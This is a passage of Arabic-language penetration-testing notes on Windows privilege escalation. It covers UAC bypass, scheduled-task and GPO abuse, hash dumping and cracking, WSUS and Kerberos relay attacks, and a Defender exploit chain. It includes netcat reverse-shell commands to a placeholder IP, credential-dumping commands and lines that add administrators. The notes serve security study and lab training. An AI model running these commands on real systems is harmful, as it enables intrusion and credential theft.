Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name "Shell" -Value "explorer.exe"     # رجّعها
```

📌 **الشرح:** `Shell` هو البرنامج اللي بيشتغل كواجهة بعد الـ login (الافتراضي `explorer.exe`)، و `Userinit` بيشتغل قبله. لو حطيت برنامجك بعد `explorer.exe` بفاصلة بيشتغل الاتنين مع كل login. لو غيّرتها لـ `cmd.exe` بس، اليوزر هيلاقي cmd بدل الـ desktop (واضح جدًا).

## 10.6 Registry Hives (للمعرفة)

| الـ Key | الملف على الديسك |
|---|---|
| `HKLM\SAM` | `C:\Windows\System32\config\SAM` |
| `HKLM\SECURITY` | `C:\Windows\System32\config\SECURITY` |
| `HKLM\SOFTWARE` | `C:\Windows\System32\config\SOFTWARE` |
| `HKLM\SYSTEM` | `C:\Windows\System32\config\SYSTEM` |
| `HKU\.DEFAULT` | `C:\Windows\System32\config\DEFAULT` |
| `HKCU` | `C:\Users\<User>\NTUSER.DAT` |
| `HKCU\Software\Classes` | `C:\Users\<User>\AppData\Local\Microsoft\Windows\UsrClass.dat` |
| `HKCR` | مش ملف — دمج لـ `HKLM\SOFTWARE\Classes` + `HKCU\Software\Classes` |
| `HKCC` | مش ملف — link لـ `HKLM\SYSTEM\CurrentControlSet\Hardware Profiles\Current` |

📌 **الشرح:** الملفات دي مقفولة وويندوز شغال، عشان كده بتستخدم `reg save` أو Shadow Copies عشان تنسخها.

> 🧪 **مثال تطبيقي:** `reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` = 1 و**نفس القيمة في HKCU** ← MSI بيضيف يوزرك لـ Administrators ← `msiexec /quiet /qn /i C:\Temp\add.msi` ← اتسطب كـ SYSTEM ← local admin. لو مفتاح واحد بس = 1 الهجوم **مش هيشتغل**.

---

# 1️⃣1️⃣ Scheduled Tasks

![Scheduled task abuse](images/diag-lpe-schtask.png)
*الـ task شغال كـ **SYSTEM**، بس الملف اللي بيشغّله **writable**: (1) `schtasks /query /v` ← (2) `icacls` ← `Users:(M)` ← (3) ضيف أمرك ← (4-5) أول trigger ← أمرك اشتغل كـ SYSTEM.*

```powershell
Get-ScheduledTask | ?{ $_.TaskPath -notlike "\Microsoft*" } | select TaskName,TaskPath,State
schtasks /query /fo LIST /v
Get-ScheduledTask -TaskName "MyTask" | Get-ScheduledTaskInfo           # آخر وأقرب تشغيل
Get-ScheduledTask -TaskName "MyTask" | Format-List *
(Get-ScheduledTask -TaskName "MyTask").Actions                          # البرنامج والـ arguments
(Get-ScheduledTask -TaskName "MyTask").Principal                        # بيشتغل بأنهي يوزر
Get-ScheduledTask | ForEach-Object { [pscustomobject]@{Name=$_.TaskName; User=$_.Principal.UserId; Exec=$_.Actions.Execute; Args=$_.Actions.Arguments} }
Export-ScheduledTask -TaskName "MyTask" -TaskPath "\"
```

📌 **الشرح:** دوّر على tasks:
1. شغالة كـ **SYSTEM** أو أدمن (`Principal.UserId`).
2. بتشغّل **ملف قابل للكتابة** (`icacls` على `Actions.Execute`) أو script في فولدر قابل للكتابة.
3. بتتكرر (كل دقيقة / ساعة) عشان متستناش كتير.

الـ filter `-notlike "\Microsoft*"` بيشيل tasks ويندوز الأصلية (مئات) عشان تركّز على اللي اتعملت يدوي.

```powershell
icacls "C:\Scripts\backup.ps1"
Add-Content "C:\Scripts\backup.ps1" "`nnet localgroup administrators <USER> /add"
```

📌 **الشرح:** لو الـ script قابل للكتابة، ضيف سطرك واستنى الـ task تشتغل.

> 🧪 **مثال تطبيقي:** task اسمه `DailyCleanup` كـ SYSTEM بيشغّل `C:\Scripts\cleanup.ps1` كل ساعة ← `icacls C:\Scripts\cleanup.ps1` ← `BUILTIN\Users:(M)` ← `Add-Content C:\Scripts\cleanup.ps1 'net localgroup administrators corp\student1 /add'` ← بعد ساعة إنت أدمن ← **رجّع السكريبت زي ما كان**.

---

# 1️⃣2️⃣ UAC Bypass

## الفكرة

**UAC** بيخلي حتى الأدمن يشتغل بـ token **Medium Integrity** (صلاحيات عادية)، ولما يحتاج صلاحيات أعلى بيطلع prompt. الـ UAC bypass معناه: إنت **already أدمن** بس عايز توصل لـ **High Integrity** من غير ما الـ prompt يظهر. (مايكروسوفت مش بتعتبر UAC حد أمني).

![UAC bypass بـ fodhelper](images/diag-lpe-uac.png)
*(1) أمرك في `HKCU\Software\Classes\ms-settings\Shell\Open\command` ← (2) `fodhelper.exe` بيعمل auto-elevate من غير prompt ← (3) بيقرا الـ handler من HKCU الأول ← (4) أمرك اشتغل **High integrity**. للأدمنز بس، ومش شغال مع "Always notify".*

```powershell
whoami /groups | findstr /i "Label"           # Medium Mandatory Level = محتاج bypass
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
```

📌 **الشرح:** `EnableLUA = 1` يعني UAC شغال، `0` مقفول. `ConsentPromptBehaviorAdmin` بيحدد مستوى الـ prompt للأدمنز:

| القيمة | السلوك |
|---|---|
| `0` | يرفع الصلاحيات من غير أي prompt |
| `1` | يطلب credentials على الـ Secure Desktop |
| `2` | يطلب موافقة على الـ Secure Desktop (Always Notify) |
| `3` | يطلب credentials على الـ desktop العادي |
| `4` | يطلب موافقة على الـ desktop العادي |
| `5` | يطلب موافقة للبرامج اللي مش من ويندوز بس **(الافتراضي)** |

## مستوى 0 – مفيش prompt

```powershell
Start-Process -FilePath "powershell.exe" -Verb RunAs
Start-Process -FilePath "C:\Users\Public\nc64.exe" -ArgumentList "<IP> <PORT> -e cmd.exe" -Verb RunAs -WindowStyle Hidden
```

📌 **الشرح:** `-Verb RunAs` = "Run as administrator"، وبما إن مفيش prompt بيترفع على طول.

## مستوى 5 (الافتراضي) – fodhelper

[![GitHub](https://img.shields.io/badge/GitHub-hfiref0x%2FUACME-181717?logo=github)](https://github.com/hfiref0x/UACME)

```powershell
New-Item -Path 'HKCU:\Software\Classes\ms-settings\shell\open\command' -Force
Set-ItemProperty -Path 'HKCU:\Software\Classes\ms-settings\shell\open\command' -Name 'DelegateExecute' -Value '' -Type String
Set-ItemProperty -Path 'HKCU:\Software\Classes\ms-settings\shell\open\command' -Name '(Default)' -Value 'C:\Users\Public\nc64.exe <IP> <PORT> -e cmd.exe' -Type String
Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden

# تنظيف
Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force
```

📌 **الشرح:** `fodhelper.exe` برنامج ويندوز موقّع وعنده **auto-elevate** (بيترفع لـ High من غير prompt في المستوى 5). لما بيشتغل بيفتح `ms-settings:`، وويندوز بيدوّر على handler للبروتوكول ده في **HKCU أولًا** (اللي إنت تقدر تكتب فيه من غير admin) قبل HKCR. فبتحط أمرك هناك، وتشغّل fodhelper، فيتنفذ أمرك **High Integrity**. ⚠️ Defender بيكشف الـ key ده دلوقتي. مشروع **UACME** فيه عشرات التكنيكات التانية. مش بيشتغل في المستويين 1 و 2.

## مستويات 1-4

📌 **الشرح:** الـ auto-elevate bypasses مش بتشتغل. محتاج طريق تاني زي **AlwaysInstallElevated** (10.1) لو مفعّل، أو استغلال service / task بيشتغل كـ SYSTEM.

> 🧪 **مثال تطبيقي:** shell كـ `corp\helpdesk` (عضو في local Administrators)، بس `whoami /groups` بيقول **Medium Mandatory Level** ← `reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /ve /d "cmd.exe /c <command>" /f` و `reg add ... /v DelegateExecute /f` ← `fodhelper.exe` ← الأمر اشتغل **High** ← `reg delete HKCU\Software\Classes\ms-settings /f`.

---

# 1️⃣3️⃣ Windows Hashes

## أنواع الـ Hashes

| النوع | فين | بيتعمل له Pass-the-Hash؟ | hashcat mode |
|---|---|---|---|
| **LM** | SAM (قديم، مقفول افتراضيًا) | ✅ | `3000` |
| **NTLM (NT)** | SAM / NTDS.dit / LSASS | ✅ | `1000` |
| **Net-NTLMv1** | على الشبكة (challenge-response) | ❌ (relay بس) | `5500` |
| **Net-NTLMv2** | على الشبكة (challenge-response) | ❌ (relay بس) | `5600` |

![الـ hashes المحلية – SAM و SYSTEM](images/diag-lpe-sam.png)
*محتاج admin / SYSTEM أو SeBackup أو shadow copy: `reg save` للـ SAM والـ SYSTEM (الـ bootkey) ← secretsdump، أو `lsadump::sam` في الذاكرة ← NT hash الأدمن المحلي ← PtH (ريموت للـ RID 500 بس، أو لو `LocalAccountTokenFilterPolicy = 1`).*

```powershell
reg query HKLM\System\CurrentControlSet\Control\Lsa /v NoLMHash                  # 1 = LM hashes مش بتتخزن
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v LMCompatibilityLevel      # مش موجود / 3+ = NTLMv2 بس
```

📌 **الشرح:** `NoLMHash=1` (الافتراضي من Vista) يعني LM مش بيتخزن. `LMCompatibilityLevel`: لو أقل من 3 الجهاز ممكن يبعت **Net-NTLMv1** (أسهل في الكسر بكتير).

## إزاي بتتحسب

```text
LM:
 1. حوّل الباسورد لـ uppercase
 2. كمّله لـ 14 حرف بـ NULL
 3. قسّمه لجزئين كل واحد 7 حروف
 4. اعمل DES key من كل جزء
 5. شفّر النص "KGS!@#$%" بكل key
 6. ادمج الناتجين = LM hash

NTLM:
 MD4(UTF-16-LE(password))

Net-NTLMv1:
 C = server challenge (8 bytes)
 K1 | K2 | K3 = NT-hash + 5 bytes صفر
 response = DES(K1,C) | DES(K2,C) | DES(K3,C)

Net-NTLMv2:
 SC = server challenge, CC = client challenge
 CC* = (X, time, CC2, domain name)
 v2-Hash = HMAC-MD5(NT-Hash, username, domain)
 LMv2 = HMAC-MD5(v2-Hash, SC, CC)
 NTv2 = HMAC-MD5(v2-Hash, SC, CC*)
 response = LMv2 | CC | NTv2 | CC*
```

📌 **الشرح:** **LM** ضعيف جدًا: uppercase بس، ومتقسّم لجزئين كل واحد 7 حروف بيتكسروا لوحدهم. **NTLM** مجرد MD4 من غير salt ← نفس الباسورد = نفس الـ hash في أي جهاز. **Net-NTLM** مش hash متخزن، ده رد على challenge بيتبعت على الشبكة — مينفعش Pass-the-Hash بيه، بس ممكن تكسره أو تعمل له relay.

## Dump الـ Hashes

```text
mimikatz # privilege::debug
mimikatz # token::elevate
mimikatz # lsadump::sam                   # hashes اليوزرز المحليين من الـ SAM
mimikatz # sekurlsa::logonpasswords       # credentials اليوزرز اللي عاملين login (من ذاكرة LSASS)
mimikatz # lsadump::secrets               # LSA secrets (باسوردات services، الـ machine account ...)
```

📌 **الشرح:** `lsadump::sam` بيقرا الـ **SAM** (اليوزرز المحليين). `sekurlsa::logonpasswords` بيقرا ذاكرة **LSASS** (اليوزرز اللي عاملين login دلوقتي — بما فيهم يوزرز دومين). `token::elevate` بيخليك تنتحل SYSTEM عشان تقرا الـ SAM.

## سرقة Net-NTLM بـ Responder

[![GitHub](https://img.shields.io/badge/GitHub-lgandx%2FResponder-181717?logo=github)](https://github.com/lgandx/Responder)

```bash
sudo python3 Responder.py -I <INTERFACE>
```

```powershell
# على الضحية – أي وصول لـ share على جهازك
dir \\<ATTACKER_IP>\test
```

📌 **الشرح:** Responder بيعمل SMB server وهمي. أي جهاز يحاول يوصل لـ share عندك بيبعت Net-NTLMv2 بتاع اليوزر تلقائي، و Responder بيعرضه. كمان بيعمل poisoning لـ LLMNR / NBT-NS (لما حد يكتب اسم جهاز غلط في الشبكة).

## الكسر

```bash
curl -L https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Leaked-Databases/rockyou.txt.tar.gz -o rockyou.txt.tar.gz
tar -xvf rockyou.txt.tar.gz

hashcat -m 3000 hash.txt rockyou.txt      # LM
hashcat -m 1000 hash.txt rockyou.txt      # NTLM
hashcat -m 5500 hash.txt rockyou.txt      # Net-NTLMv1
hashcat -m 5600 hash.txt rockyou.txt      # Net-NTLMv2

john --format=lm        --wordlist=rockyou.txt hash.txt
john --format=nt        --wordlist=rockyou.txt hash.txt
john --format=netntlm   --wordlist=rockyou.txt hash.txt
john --format=netntlmv2 --wordlist=rockyou.txt hash.txt
```

📌 **الشرح:** `-m` نوع الـ hash. بدون `-a` hashcat بيستخدم wordlist (`-a 0`). (في الملاحظات الأصلية كان `-a 3` = brute-force بـ mask، ودي مش بتستخدم الـ wordlist.)

> 🧪 **مثال تطبيقي:** أدمن على `WS01` ← `reg save HKLM\SAM sam` و `reg save HKLM\SYSTEM system` ← `secretsdump.py -sam sam -system system LOCAL` ← NT hash الـ **Administrator (RID 500)** ← `nxc smb 10.0.10.0/24 -u Administrator -H <hash> --local-auth` ← نفس الباسورد على 12 جهاز (`Pwn3d!`) ← ده بالظبط اللي **LAPS** بيمنعه.

---

# 1️⃣4️⃣ Leaked Handles

[![GitHub](https://img.shields.io/badge/GitHub-lab52io%2FLeakedHandlesFinder-181717?logo=github)](https://github.com/lab52io/LeakedHandlesFinder)

## الفكرة

- **Handle** = مرجع خاص بكل process لـ kernel object (process، thread، token، file). كل process ليه **handle table** خاص بيه، والـ handles هي البوابة الأساسية من user-mode للـ objects المميزة في الـ kernel.
- **Handle Inheritance:** لما process بيعمل process ابن بـ `bInheritHandles = TRUE`، كل الـ handles المعلّمة كـ inheritable **بتتنسخ** في جدول الابن — **من غير ما يتعمل check تاني على الصلاحيات**.
- **Handle Leakage:** لو process شغال كـ **SYSTEM** فتح handle على process / token مميز (بـ access mask قوي زي `PROCESS_ALL_ACCESS`) وبعدين عمل process ابن بصلاحيات **أقل** وورّثه الـ handles ← الابن (اللي إنت متحكم فيه) معاه handle على object بتاع SYSTEM بنفس الصلاحيات.

```mermaid
flowchart LR
    S["Process كـ SYSTEM<br/>فاتح handle على process مميز<br/>(PROCESS_ALL_ACCESS)"] -- "CreateProcess<br/>bInheritHandles=TRUE" --> L["Process ابن<br/>Low-priv (تحت تحكمك)"]
    L -- "بيستخدم الـ handle الموروث" --> X["Inject / Duplicate Token<br/>← SYSTEM shell"]
```

```powershell
.\LeakedHandlesFinder.exe
```

📌 **الشرح:** بيعمل enumeration لكل الـ handles المسرّبة في النظام (process low-priv معاه handle على process / thread / token بتاع high-priv)، وبيقدر يستغلها تلقائي عشان يشغّل process بصلاحيات عالية. السيناريو الشائع: برامج third-party (updaters، services) بتشغّل UI أو helper كيوزر عادي وبتورّثه handles.

---

# 1️⃣5️⃣ Missing Patches & Kernel Exploits

![من رقم الـ build لـ exploit](images/diag-lpe-kernel.png)
*`systeminfo` / `Get-HotFix` ← WES-NG / Watson ← فلتر على "Elevation of Privilege" ← **جرّب في لاب بنفس الـ build الأول** ← الـ kernel exploit ممكن يوقّع الجهاز، فهو آخر حل.*

## WES-NG

[![GitHub](https://img.shields.io/badge/GitHub-bitsadmin%2Fwesng-181717?logo=github)](https://github.com/bitsadmin/wesng)

```powershell
systeminfo > sysinfo.txt        # على الضحية
```

```bash
python3 wes.py --update
python3 wes.py sysinfo.txt -i "Elevation of Privilege" --exploits-only
```

📌 **الشرح:** بياخد output الـ `systeminfo` ويقارنه بقاعدة بيانات مايكروسوفت، ويطلّع الـ CVEs اللي الجهاز مش متعمل له patch فيها. `-i "Elevation of Privilege"` بيفلتر على الـ privesc بس، و `--exploits-only` اللي ليها exploit عام. ⚠️ الـ kernel exploits ممكن توقّع الجهاز — آخر حل.

## HiveNightmare / SeriousSAM (CVE-2021-36934)

[![GitHub](https://img.shields.io/badge/GitHub-GossiTheDog%2FHiveNightmare-181717?logo=github)](https://github.com/GossiTheDog/HiveNightmare)

```powershell
icacls C:\Windows\System32\config\SAM
# لو فيه:  BUILTIN\Users:(I)(RX)  ← الجهاز مصاب
vssadmin list shadows            # لازم يكون فيه shadow copy
.\HiveNightmare.exe
```

📌 **الشرح:** في بعض إصدارات Windows 10 / 11، ملفات الـ SAM و SYSTEM و SECURITY كانت قابلة للقراءة من أي يوزر. الملفات نفسها مقفولة، بس لو فيه **Shadow Copy** تقدر تقراهم منها (`\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM`). بعدها `secretsdump` زي SeBackup.

> 🧪 **مثال تطبيقي:** `systeminfo > sysinfo.txt` على السيرفر ← على جهازك: `wes.py sysinfo.txt -i "Elevation of Privilege" --exploits-only` ← CVE لـ component مش متحدّث ← جرّبنا الـ exploit على VM بنفس الـ build ← اشتغل ← استخدمناه على الهدف **كآخر حل** بعد ما ملقيناش misconfiguration.

---

# 1️⃣6️⃣ GPO Abuse (Local Admin عن طريق GPO)

[![GitHub](https://img.shields.io/badge/GitHub-FSecureLABS%2FSharpGPOAbuse-181717?logo=github)](https://github.com/FSecureLABS/SharpGPOAbuse)
[![GitHub](https://img.shields.io/badge/GitHub-synacktiv%2FGPOddity-181717?logo=github)](https://github.com/synacktiv/GPOddity)

![GPO abuse ← local admin](images/diag-lpe-gpo-local.png)
*(1) Write على GPO مربوط بالجهاز ← SharpGPOAbuse (`--AddLocalAdmin` أو immediate task) ← (2-3) أول refresh (حوالي 90 دقيقة أو `gpupdate /force`) الـ Group Policy client بيطبّقه كـ SYSTEM ← (4) إنت local admin.*

```powershell
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount <USER> --GPOName "<Vulnerable GPO>"
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c net localgroup administrators <USER> /add" --GPOName "<Vulnerable GPO>"
gpupdate /force
```

📌 **الشرح:** لو معاك صلاحية تعديل على **GPO** مطبّق على الجهاز (من الـ ACL enumeration في نوتة AD)، تقدر تضيف نفسك Local Admin أو تعمل scheduled task بيشتغل كـ SYSTEM على كل الأجهزة اللي الـ GPO مطبّق عليها. `gpupdate /force` بيطبّق التغيير على طول بدل ما تستنى (~90 دقيقة).

📌 **GPOddity:** لو معاك صلاحية write على الـ GPO object في LDAP بس (مش على ملفاته في SYSVOL)، أو قدرت تعمل **NTLM relay** لحساب ليه الصلاحية دي، بتغيّر خاصية `gPCFileSysPath` عشان تشاور على SMB share بتاعك فيه GPO خبيث — الأجهزة بتسحب الـ policy من عندك. التفاصيل في مقالة Synacktiv في المراجع.

> 🧪 **مثال تطبيقي:** BloodHound: جروب `IT-Support` (إحنا فيه) عنده **GenericWrite** على GPO `Workstations-Policy` المربوط بـ OU الـ workstations ← `SharpGPOAbuse.exe --AddLocalAdmin --UserAccount student1 --GPOName "Workstations-Policy"` ← `gpupdate /force` (أو استنى) ← `student1` local admin على كل الـ workstations ← شيل التعديل بعد كده. (تفاصيل أكتر في نوتة AD-Privilege-Escalation – قسم GPO.)

---

# 🏭 Feature Abuse – Jenkins (Enterprise Applications)

📌 **الفكرة:** برامج الـ enterprise كتير (CI/CD، مونيتورنج، إدارة) محتاجة صلاحيات **Administrator / SYSTEM** على الويندوز، ومش متصممة بالأمان في دماغها. **Feature abuse** = بتستخدم ميزة **شرعية** في البرنامج لتنفيذ أوامر — مفيش ثغرة ولا patch، فالـ blue team نادرًا بيركّز عليها.

**طريقتين لتنفيذ أوامر على Jenkins Master:**

| الصلاحية | الطريقة |
|---|---|
| **Admin** على Jenkins | `http://<jenkins>/script` ← **Script Console** بيشغّل Groovy |
| **Configure** على build (مش admin) | ضيف **Build Step** ← "Execute Windows Batch Command" ← `powershell -c <command>` |

```groovy
// Script Console (Admin)
def sout = new StringBuffer(), serr = new StringBuffer()
def proc = '[INSERT COMMAND]'.execute()
proc.consumeProcessOutput(sout, serr)
proc.waitForOrKill(1000)
println "out> $sout err> $serr"
```

---

# 🔄 WSUS over HTTP

[![GitHub](https://img.shields.io/badge/GitHub-GoSecure%2Fpywsus-181717?logo=github)](https://github.com/GoSecure/pywsus)

![WSUS over HTTP](images/diag-lpe-wsus.png)
*(1) `WUServer` بـ **http** ← (2) الـ update check بيعدّي عليك (proxy أو ARP أو WPAD) ← (3) "update" مزيّف = binary موقّع من مايكروسوفت (PsExec) بـ arguments بتاعتك ← (4) الجهاز بيسطبه كـ SYSTEM.*

```powershell
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer
```

📌 **الشرح:** الشركات بتستخدم **WSUS** (سيرفر داخلي) لتوزيع الـ updates. لو `UseWUServer = 1` والـ `WUServer` بيبدأ بـ **`http://`** (مش https)، الاتصال مش متشفّر. لو تقدر تعمل **MITM** للترافيك ده (أو تتحكم في الـ proxy بتاع اليوزر، لأن Windows Update بيستخدم proxy اليوزر في بعض الإعدادات)، تقدر تحقن "update" مزيّف — بيكون binary موقّع من مايكروسوفت (زي `PsExec`) بـ arguments إنت مختارها، وخدمة Windows Update بتشغّله كـ **SYSTEM**. **pywsus** بيعمل WSUS server وهمي للغرض ده.

> 🧪 **مثال تطبيقي:** `reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer` ← `http://wsus.corp.local:8530` ← من جهاز على نفس الـ segment: ARP spoofing + `pywsus.py -H <attacker IP> -p 8530 -e PsExec64.exe -c '-accepteula -s cmd.exe /c "net localgroup administrators corp\student1 /add"'` ← الجهاز عمل check for updates ← نفّذ الـ "update" كـ SYSTEM.

---

# 🎟️ KrbRelayUp (Domain-joined)

[![GitHub](https://img.shields.io/badge/GitHub-Dec0ne%2FKrbRelayUp-181717?logo=github)](https://github.com/Dec0ne/KrbRelayUp)

![KrbRelayUp](images/diag-lpe-krbrelayup.png)
*(1) machine account جديد (MAQ) ← (2) COM trigger يخلّي `HOST$` يعمل Kerberos auth لـ listener محلي ← (3) relay لـ LDAP ← RBCD على `HOST$` ← (4) S4U كـ Administrator ← (5) SCM ← service كـ SYSTEM. محتاج **LDAP signing مش إجباري**.*

```powershell
# 1) Relay: يعمل machine account جديد ويضبط RBCD على الجهاز الحالي
.\KrbRelayUp.exe relay -Domain <domain.local> -CreateNewComputerAccount -ComputerName evil$ -ComputerPassword <Pass123!>

# 2) Spawn: ياخد تذكرة كـ Administrator على الجهاز ويشغّل SYSTEM
.\KrbRelayUp.exe spawn -m rbcd -d <domain.local> -dc <DC.domain.local> -cn evil$ -cp <Pass123!>
```

📌 **الشرح:** privesc **عام** على أي جهاز متصل بدومين لو **LDAP Signing مش إجباري** (الافتراضي القديم) ويقدر أي يوزر يضيف machine accounts (`ms-DS-MachineAccountQuota = 10` افتراضيًا). الفكرة:
1. بيجبر حساب الجهاز (SYSTEM) يعمل **Kerberos authentication** محلي، وبيعمل له **relay لـ LDAP** على الـ DC.
2. بالـ authentication ده بيعدّل `msDS-AllowedToActOnBehalfOfOtherIdentity` على الجهاز نفسه (**RBCD**) عشان يثق في machine account إنت عامله.
3. بالـ machine account ده بيطلب تذكرة **S4U** باسم Administrator على الجهاز ويشغّل service كـ SYSTEM.

⚠️ الـ syntax بيختلف شوية بين النسخ — راجع الـ README. فيه كمان وضع `shadowcred` و `adcs` بدل `rbcd`.

> 🧪 **مثال تطبيقي:** domain user عادي على `WS01`، والـ DC مش فارض LDAP signing، و MachineAccountQuota = 10 ← `KrbRelayUp.exe relay ... -CreateNewComputerAccount -ComputerName evil$` ← `KrbRelayUp.exe spawn -m rbcd ... -cn evil$` (الأوامر فوق) ← cmd كـ **SYSTEM** على `WS01` ← بعد كده امسح RBCD من على `WS01$` وبلّغ عن `evil$`. نفس فكرة RBCD اللي في نوتة **AD-Kerberos-Delegation**.

---

# 🧵 Named Pipe Client Impersonation

![Named pipe impersonation](images/diag-lpe-named-pipe.png)
*(1) process معاه **SeImpersonate** بيعمل named pipe ← (2) بيخدع / يجبر component شغال كـ SYSTEM يتصل بيه (RPC، DCOM، Spooler، EFS) ← (3-4) `ImpersonateNamedPipeClient` ← token الـ SYSTEM ← (5) process جديد كـ SYSTEM. دي فكرة **كل الـ Potatoes**.*

```powershell
[System.IO.Directory]::GetFiles("\\.\pipe\")                 # كل الـ named pipes الموجودة
Get-ChildItem \\.\pipe\
.\accesschk.exe /accepteula -w \pipe\* | findstr /i "Everyone Users"
```

📌 **الشرح:** **Named Pipe** = قناة اتصال بين processes. السيرفر اللي عامل الـ pipe يقدر ينادي `ImpersonateNamedPipeClient()` وياخد **هوية الـ client** اللي اتصل بيه — **بشرط يكون معاه SeImpersonatePrivilege**. ده بالظبط أساس PrintSpoofer وأغلب الـ Potatoes: بتعمل pipe وتجبر service بيشتغل كـ SYSTEM يتصل بيه.
🎯 كمان دوّر على pipes بتاعة برامج third-party مفتوحة لـ `Everyone` بـ write — ممكن تبعت لها أوامر تتنفذ كـ SYSTEM.

> 🧪 **مثال تطبيقي:** `xp_cmdshell` على SQL Server شغال بحساب `NT Service\MSSQLSERVER` ← `whoami /priv` ← SeImpersonate ← `PrintSpoofer64.exe -c "cmd /c whoami > C:\Temp\o.txt"` ← `nt authority\system`. PrintSpoofer بيعمل pipe بالشكل `\\.\pipe\<random>\pipe\spoolss` ويخلّي الـ Spooler (SYSTEM) يتصل بيه ← بالظبط الرسمة.

---

# 🧾 CVE-2019-1388 (Certificate Dialog)

📌 **الفكرة:** في Windows 7 لحد Windows 10 1809 / Server 2019 من غير patch نوفمبر 2019، نافذة الـ UAC بتعرض تفاصيل شهادة البرنامج، وفيها لينك "Issued by" بيفتح **متصفح شغال كـ SYSTEM**.

![CVE-2019-1388](images/diag-lpe-cve-2019-1388.png)
*(1-2) UAC prompt لـ `hhupd.exe` ← تفاصيل الشهادة ← لينك "Issued by" ← (3) المتصفح بيفتح كـ child لـ `consent.exe` = **SYSTEM** ← (4) Save As ← `cmd.exe` ← (5) cmd كـ SYSTEM. محتاج GUI وجهاز مش متحدّث.*

📌 **الخطوات (محتاج GUI):**
1. كليك يمين على `hhupd.exe` (برنامج قديم موقّع بشهادة فيها اللينك ده) ← **Run as administrator**.
2. في نافذة UAC: **Show more details** ← **Show information about the publisher's certificate**.
3. اضغط على اللينك في **Issued by** ← المتصفح بيفتح كـ SYSTEM. اقفل نافذة الـ UAC.
4. في المتصفح: **Save As** (`Ctrl + S`) ← في الـ address bar اكتب `C:\Windows\System32\cmd.exe` واضغط Enter ← cmd كـ SYSTEM.

---

# 🗑️ Arbitrary File Delete / Move → SYSTEM

📌 **الفكرة:** كتير من الثغرات في البرامج (antivirus، updaters، installers) بتديك بس قدرة إنك تخلي process مميز **يمسح** أو **ينقل** ملف/فولدر إنت مختاره (غالبًا عن طريق **symlinks / junctions**). ده لوحده مش shell، بس ممكن يتحوّل لـ SYSTEM:
- **Config.msi rollback:** لما Windows Installer بيسطب MSI بيعمل فولدر `C:\Config.msi` فيه rollback scripts. لو قدرت **تمسح** الفولدر ده في اللحظة المناسبة وتعمله من جديد بـ rollback script بتاعك، الـ installer بينفّذه كـ SYSTEM وقت الـ rollback.
- **Junctions:** بتعمل junction من فولدر إنت تتحكم فيه لفولدر محمي (`C:\Windows\System32\...`)، فلما الـ process المميز يكتب / يمسح في فولدرك، هو فعليًا بيأثر على الفولدر المحمي.

📌 ده تكنيك متقدم بيُستخدم في استغلال ثغرات CVE محددة — مش misconfiguration بتلاقيها بالـ enumeration.

![Arbitrary file delete ← SYSTEM](images/diag-lpe-file-delete.png)
*(1) MSI install بيعمل `C:\Config.msi` ← (2) الثغرة بتخلّي process مميز **يمسحه** ← (3) تعمله إنت بـ ACL ضعيف وتحط rollback files ← (4-5) الـ Installer بيعمل rollback بملفاتك كـ SYSTEM ← code execution.*

---

# 🛡️💥 ShieldBreak – استغلال Microsoft Defender نفسه (2026)

> ℹ️ **CVE-2026-69414** (CVSS 7.8) — اتنشر PoC بتاعه في 12 أغسطس 2026 من الباحث **Nightmare Eclipse / Chaotic Eclipse**. شغال على **Windows 11 25H2** و **Windows Server 2025** (والباحث بيقول Windows 10 مصاب برضه بس مش متجرّب). بيوصل من **يوزر عادي لـ SYSTEM**، ومحتاج Defender يكون **شغال**.
> ⚠️ الـ PoC مش متضمن هنا. النوتة بتشرح الفكرة والتقنيات اللي بيستخدمها وإزاي تكشفه. حالة الـ patch: Microsoft قالت إنها "بتشتغل على update"، واختبار Tom's Hardware على جهاز Windows 11 عليه آخر updates منجحش — يعني غالبًا اتقفل. اتأكد من صفحة **CVE-2026-69414** على MSRC.

## الفكرة الأساسية

**Defender شغال كـ SYSTEM** وبيعمل عمليات على الملفات (scan، quarantine، remediation، cloud hydration). لو يوزر عادي قدر يتحكم في **الملف اللي Defender بيكتبه أو المكان اللي بيكتب فيه**، يقدر يخلي Defender يكتب ملف خبيث في مكان محمي زي `System32`. يعني الـ antivirus نفسه بيتحوّل لأداة كتابة بصلاحيات SYSTEM.

## سلسلة الاستغلال

```mermaid
flowchart TD
    A["1. ملف EICAR<br/>يجبر Defender يعمل scan و remediation"] --> B["2. Object Manager Symlinks<br/>تحويل مسار الـ scan لـ System32"]
    B --> C["3. Cloud Filter API (cfapi) callback<br/>تغيير محتوى الملف أثناء cloud-hydration scan"]
    C --> D["4. CLFS<br/>تبديل الـ identity file وبيانات الـ hydration"]
    D --> E["5. Defender كـ SYSTEM يكتب<br/>C:\Windows\System32\phoneinfo.dll"]
    E --> F["6. Scheduled Task QueueReporting<br/>بيشغّل wermgr.exe -upload بأعلى صلاحيات"]
    F --> G["7. wer.dll بيحمّل phoneinfo.dll<br/>(Phantom DLL)"]
    G --> H["conhost.exe كـ NT AUTHORITY\SYSTEM"]
```

## التقنيات اللي بيجمعها (كل واحدة لوحدها مفيدة تفهمها)

### 1) Bait File (EICAR)

📌 **EICAR** نص اختبار متفق عليه كل الـ antiviruses بتعتبره "malware". بيُستخدم هنا كطُعم: تحطه في ملف فيجبر Defender **يتعامل مع الملف ده** (scan و remediation) في الوقت اللي إنت عايزه. نفس الطُعم كان مستخدم في RoguePlanet.

### 2) Object Manager Symbolic Links

